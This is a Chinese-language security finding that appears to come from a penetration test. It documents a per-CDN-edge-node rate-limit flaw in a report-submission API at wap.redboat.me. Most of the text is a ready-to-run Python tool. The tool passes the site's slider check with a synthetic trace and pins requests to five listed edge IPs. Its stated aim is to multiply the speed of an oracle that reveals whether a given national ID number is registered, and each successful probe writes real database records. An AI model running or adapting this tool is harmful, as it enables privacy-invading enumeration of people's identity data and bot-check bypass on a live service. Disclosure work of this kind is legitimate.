# POST /api/reports 限速桶按 CDN 边缘节点独立计数 → 枚举配额放大

## 1. 原理与价值

`POST /api/reports`（报备提交）的节流中间件返回：

```
X-RateLimit-Limit: 8
X-RateLimit-Remaining: 7..0
X-RateLimit-Reset: <unix ts>
Retry-After: <sec>
```

这套桶的**键既不是客户端 IP，也不是账号/会话**，而是「**每个 CDN 边缘节点 × 每个窗口**」各自独立计数：

- 同一 cookie jar 钉在节点 A 打满（第 9 发 429）后，8 秒内切节点 B 立刻 200 / rem=6；
- 回打 A 仍 429（排除窗口刚好滑动）；
- A、B 各自的 `X-RateLimit-Reset` 不同（12:35:00 vs 12:36:04）——共享单桶不可能有两个 reset。

因此单窗口可用提交量 = `8 × 已登记边缘节点数`。本环境 5 个 A 记录各持独立桶 → **≥40 次/窗口**。

用途：放大 `redboat-reports-identity-number-registered-oracle`（rb#29192，finding 3630）的存在性枚举速率。
那条 oracle 是：同一 identity_number 换 name/phone 仍回 `409 {"code":"already_reported"}`，全新号回 `200 + {"reference":...}`。
本条只负责把它的**实测速率**从 8 次/窗口抬到 ≥40 次/窗口，且**不需要任何代理池**——5 个边缘 IP 都是 wap.redboat.me 自身的历史 A 记录，DNS 轮询即可自然命中。

## 2. 前置条件

1. **过滑块**（另见 rb#29166）：`GET /` → 页面内嵌 `data-challenge="..."` 与 `<meta name="csrf-token" content="...">` → 26 点线性 trace `POST /browser-verification/verify {"id":<challenge>,"duration":1000,"trace":[...]}` → 200 `{"verified":true}` → 再 `GET /` 得真实站点页（约 19372B）。
2. **会话跨节点共享**：`XSRF-TOKEN` + `-session` cookie 以及「已通过人机验证」状态在任意边缘节点都有效（实测 A/B/C 三节点 `GET /` 均 200/19372B、csrf 串完全相同、`/admin` 均 302→`/admin/login`）。
3. 每条 `POST /api/reports` 带 `X-CSRF-TOKEN: <页面 meta csrf-token>`（注意与 cookie 版 `X-XSRF-TOKEN` 不同，本接口吃前者）。
4. 客户端必须能**钉死边缘 IP**：`http.client.HTTPSConnection` 覆盖 `connect()`，用 `ssl.wrap_socket(raw, server_hostname="wap.redboat.me")`；`Host`/SNI 固定真实域名；**全程禁用一切代理**。
5. 先做节点连通性预检（TCP/443 可达 + TLS 握手 + 证书 sha1 一致），确认「边缘节点」是唯一受控变量。

## 3. 可复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""wap.redboat.me /api/reports 限速桶按 CDN 边缘节点独立计数 —— 验证/放大探针
用法:
  python3 edge_bucket_probe.py --nodes 45.158.22.37,154.12.34.43 --mode exhaust
只打印状态码 / 限速头 / 体积，不落 PII；身份全部为虚构测试号。
"""
import argparse, http.client, json, re, socket, ssl, sys, time, uuid

HOST = "wap.redboat.me"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


class Pinned(http.client.HTTPSConnection):
    """把连接钉死到指定边缘 IP，SNI/Host 保持真实域名。"""
    def __init__(self, ip, timeout=12):
        super().__init__(HOST, 443, timeout=timeout)
        self._ip = ip
        self._ctx = ssl.create_default_context()

    def connect(self):
        raw = socket.create_connection((self._ip, self.port), self.timeout)
        self.sock = self._ctx.wrap_socket(raw, server_hostname=HOST)


def req(ip, method, path, cookie=None, body=None, csrf=None):
    c = Pinned(ip)
    h = {"Host": HOST, "User-Agent": UA,
         "Accept": "application/json", "Connection": "close"}
    if cookie:
        h["Cookie"] = cookie
    if csrf:
        h["X-CSRF-TOKEN"] = csrf
    payload = None
    if body is not None:
        payload = json.dumps(body, ensure_ascii=False)
        h["Content-Type"] = "application/json"
    c.request(method, path, body=payload, headers=h)
    r = c.getresponse()
    hlist, data = r.getheaders(), r.read()
    c.close()
    return r.status, hlist, data


def hget(hlist, name):
    for k, v in hlist:
        if k.lower() == name.lower():
            return v
    return ""


def jar_add(hlist, jar):
    for k, v in hlist:
        if k.lower() == "set-cookie":
            kv = v.split(";", 1)[0]
            if "=" in kv:
                n, val = kv.split("=", 1)
                jar[n.strip()] = val.strip()
    return jar


def ck(jar):
    return "; ".join(f"{k}={v}" for k, v in jar.items())


def bootstrap(ip):
    """GET / 取 challenge+csrf → 26 点线性 trace 过滑块 → 返回 (cookie, csrf)"""
    jar = {}
    st, h, body = req(ip, "GET", "/")
    jar_add(h, jar)
    html = body.decode("utf-8", "replace")
    ch = re.search(r'data-challenge="([^"]+)"', html)
    cs = re.search(r'name="csrf-token" content="([^"]+)"', html)
    if not ch or not cs:
        sys.exit(f"[!] GET / 未取到 challenge/csrf: {st} {len(body)}B")
    csrf = cs.group(1)
    trace = [{"x": round(i * 100 / 25, 2), "t": i * 40} for i in range(26)]
    st2, h2, b2 = req(ip, "POST", "/browser-verification/verify",
                      cookie=ck(jar), csrf=csrf,
                      body={"id": ch.group(1), "duration": 1000, "trace": trace})
    jar_add(h2, jar)
    if st2 != 200 or b'"verified":true' not in b2:
        sys.exit(f"[!] verify 失败: {st2} {b2[:160]}")
    st3, h3, b3 = req(ip, "GET", "/", cookie=ck(jar))
    jar_add(h3, jar)
    m = re.search(r'name="csrf-token" content="([^"]+)"',
                  b3.decode("utf-8", "replace"))
    return ck(jar), (m.group(1) if m else csrf)


def fake_id(n):
    """GB11643 mod 11-2 校验位合法的虚构号（310101 号段，避开他人用过的号段）"""
    base = "31010119981207" + f"{n % 1000:03d}"
    w = [7, 9, 10, 5, 8, 4, 2, 1, 6, 3, 7, 9, 10, 5, 8, 4, 2]
    m = "10X98765432"
    return base + m[sum(int(base[i]) * w[i] for i in range(17)) % 11]


def report_body(n):
    return {
        "request_key": str(uuid.uuid4()),          # 必须 uuid4；hex 会被 422
        "name": "测试甲乙",
        "identity_number": fake_id(n),
        "phone": "1380930042",
        "province": "北京市", "city": "北京市", "district": "东城区",
        "projects": ["其他"], "other_project": f"zz251probe-{n:03d}",
        "team_count": "0", "consent": True,
    }


def send(ip, cookie, csrf, n):
    st, h, b = req(ip, "POST", "/api/reports", cookie=cookie, csrf=csrf,
                   body=report_body(n))
    return dict(code=st, limit=hget(h, "X-RateLimit-Limit"),
                rem=hget(h, "X-RateLimit-Remaining"),
                reset=hget(h, "X-RateLimit-Reset"),
                retry=hget(h, "Retry-After"), size=len(b), body=b[:120])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--nodes", required=True, help="逗号分隔的边缘 IP 清单")
    ap.add_argument("--mode", default="exhaust",
                    choices=["probe", "exhaust", "cross"])
    ap.add_argument("--gap", type=float, default=1.7, help="串行间隔秒")
    a = ap.parse_args()
    nodes = [x.strip() for x in a.nodes.split(",") if x.strip()]

    cookie, csrf = bootstrap(nodes[0])
    print(f"[*] bootstrap OK via {nodes[0]}, cookie 长度 {len(cookie)}")

    n = 0
    for idx, ip in enumerate(nodes):
        if a.mode == "probe":
            n += 1
            print(ip, send(ip, cookie, csrf, n)); continue
        for _ in range(9):                       # 8 发满 + 第 9 发应 429
            n += 1
            r = send(ip, cookie, csrf, n)
            print(ip, r)
            time.sleep(a.gap)
            if r["code"] == 429:
                break
        if a.mode == "cross" and idx > 0:
            break


if __name__ == "__main__":
    main()
```

## 4. 判据（三条，缺一不可）

| # | 操作 | 期望（独立桶成立） | 反证（共享单桶） |
|---|---|---|---|
| 1 | 节点 A 打满后，A 仍 429 且 Reset 未到期间，同一 jar 打 B | **B → 200 + rem=6** | B 也 429 |
| 2 | 取 A、B 各自打满后的 `X-RateLimit-Reset` | **两个不同的 unix ts** | 恒等 |
| 3 | A 的新窗口到点后回打 A | **200 + rem=7**，而 B 仍在封禁 | 两者同步解封 |

三条全部成立才算「按节点独立计数」。本次实测：A Reset=12:35:00、B Reset=12:36:04；A 解封 200/rem=7 时 B 仍 429。

## 5. 放大公式与定级

```
单窗口可用提交量 = 8 × 已知边缘节点数
本次 5 节点 → 8 × 5 = 40 次/窗口（实测 C/D/E 首发 rem=7 确认各自新桶）
```

定级 medium 的理由：① 只放大速率，不解除鉴权、不产生凭据、不直接泄露 PII（409 只回「已报备」）；② 单个身份证号的判定仍需一次合法提交（200 分支会写入一条真实报备记录，属数据面副作用）；③ 倍数受已知节点数限制。

## 6. 失败时的常见原因

- **走了代理**：平台 mitm / 本机 HTTP 代理会改写出口 IP 与响应头，甚至 HTTP/2 头重排 → 全阴性假结论。必须自定义 `connect()` 直连或 `--noproxy '*'`。
- **`curl --resolve` 只钉一个 IP**，且连接复用/重定向可能回落默认解析；多节点对比用 `http.client` 最稳。
- **`request_key` 不是 uuid4**（如 32 位 hex）→ 422，不消耗桶也拿不到 oracle。
- **身份证校验位不合法** → 422；用 GB11643 校验位正确的虚构号（本次用 310101 号段）。
- **challenge 一次性**，复放 verify 会 4xx；每次重新 `GET /` 取。
- **忘记串行**：同一节点 ≥1.6s 间隔才能观察到干净的 rem 递减序列；并发会打乱判据。
- **数据面副作用**：200 分支真实落库一条报备记录。验证用明显测试姓名（如「测试甲乙」+ 带 probe 标识的 other_project），并在报告里注明条数。

## 7. 观测到的原始时间线（2026-11-13 UTC）

```
12:34:36  A  第 8 发 → 200  len=243  rem: 0
12:34:38  A  第 9 发 → 429  len=39   rem: 0  Retry-After: 22  Reset: 12:35:00
12:34:44  B  同会话   → 200  len=243  rem: 6  {"reference":"89843647","queue_number":15937}
12:34:46  A  回打 A   → 429  len=39   rem: 0  Retry-After: 14  Reset: 12:35:00
12:35:25  B  打满     → 429           Retry-After: 39  Reset: 12:36:04
12:35:35  A  新窗口   → 200  rem: 7         （此时 B 仍在封禁）
```

节点清单（会轮换，现取 `dig +short <host> A`）：A=45.158.22.37、B=154.12.34.43、C=154.201.88.248、D=154.12.34.224、E=154.12.34.105。